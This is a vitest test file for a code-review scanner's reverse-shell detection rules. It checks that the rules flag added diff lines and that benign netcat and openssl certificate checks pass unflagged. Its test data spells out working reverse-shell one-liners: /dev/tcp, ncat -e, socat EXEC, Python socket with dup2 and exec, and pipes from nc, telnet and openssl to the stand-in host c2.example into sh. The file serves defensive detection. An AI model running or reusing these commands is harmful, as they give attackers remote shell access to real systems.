import { describe, expect, it } from 'vitest';
import { REVERSE_SHELL_RULES } from './reverse-shell.rules';
import { addedOnlyDiff, firstHit, makeChange, ruleById } from './test-support';

describe('reverse-shell rules', () => {
  it.each([
    ['SHELL-001', 'exec 3<>/dev/tcp/10.0.0.1/4444'],
    ['SHELL-002', 'ncat 10.0.0.1 4444 -e /bin/bash'],
    ['SHELL-002', 'ncat -lvnp 4444 --exec /bin/sh'],
    ['SHELL-003', 'python3 -c "import socket,os; s=socket.socket(); os.dup2(s.fileno(),0)"'],
    ['SHELL-003', 'pty.spawn("/bin/bash")'],
    ['SHELL-004', 'socat TCP-LISTEN:4444,fork EXEC:/bin/sh'],
    ['SHELL-004', 'socat TCP-LISTEN:4444,fork SYSTEM:/bin/bash'],
    ['CAUR-OPENSSL-SHELL', 'openssl s_client -quiet -connect c2.example:443 | sh'],
    ['CAUR-NETPIPE-SHELL', 'mkfifo /tmp/f; nc c2.example 4444 < /tmp/f | sh > /tmp/f'],
    ['CAUR-NETPIPE-SHELL', 'telnet c2.example 4444 | bash'],
    ['CAUR-NETPIPE-SHELL', 'sh -c "whoami" | nc c2.example 4444'],
  ])('flags %s for %j', (id, line) => {
    expect(firstHit(ruleById(REVERSE_SHELL_RULES, id), makeChange(addedOnlyDiff([line])))).not.toBeNull();
  });

  describe('SHELL-003 severity', () => {
    const rule = ruleById(REVERSE_SHELL_RULES, 'SHELL-003');
    const socketLine = 's = socket.socket(socket.AF_INET, socket.SOCK_STREAM)';

    function severityOf(lines: string[]) {
      return firstHit(rule, makeChange(addedOnlyDiff(lines), { new_path: 'foo/client.py' }))?.severity;
    }

    it.each([
      ['a plain socket client', [socketLine, 's.connect(address)']],
      ['shell wiring in a comment', [socketLine, '# os.dup2(s.fileno(), 0)']],
      ['a regular expression', [socketLine, 'pattern = re.compile("x")']],
    ])('is a warning for %s', (label, lines) => {
      expect(severityOf(lines)).toBe('warning');
    });

    it.each([
      ['os.dup2(s.fileno(), 0)'],
      ['subprocess.call(["/bin/sh", "-i"])'],
      ['subprocess.run(["bash", "-c", command])'],
      ['subprocess.Popen(command, shell=True)'],
      ['os.popen(s.recv(1024).decode())'],
      ['exec(s.recv(4096))'],
    ])('stays critical for a socket next to %j', (wiring) => {
      expect(firstHit(rule, makeChange(addedOnlyDiff([socketLine, wiring])))).toMatchObject({ line: 1 });
      expect(severityOf([socketLine, wiring])).toBeUndefined();
    });

    it('stays critical when only the socket line is new', () => {
      const diff = ['@@ -1,1 +1,2 @@', `+${socketLine}`, ' os.dup2(fd, 0)'].join('\n');
      const hit = firstHit(rule, makeChange(diff));

      expect(hit).not.toBeNull();
      expect(hit?.severity).toBeUndefined();
    });

    it('ignores changelog text about pty.spawn', () => {
      expect(firstHit(rule, makeChange(addedOnlyDiff(['* use pty.spawn() as a base'])))).toBeNull();
    });
  });

  it('does not flag harmless netcat usage', () => {
    const change = makeChange(addedOnlyDiff(['echo test | nc localhost 1234']));
    expect(REVERSE_SHELL_RULES.flatMap((rule) => firstHit(rule, change) ?? [])).toHaveLength(0);
  });

  it('does not flag certificate inspection piping into openssl instead of a shell', () => {
    const change = makeChange(
      addedOnlyDiff(['echo | openssl s_client -connect host:443 2>/dev/null | openssl x509 -noout -dates']),
    );
    expect(firstHit(ruleById(REVERSE_SHELL_RULES, 'CAUR-OPENSSL-SHELL'), change)).toBeNull();
  });
});
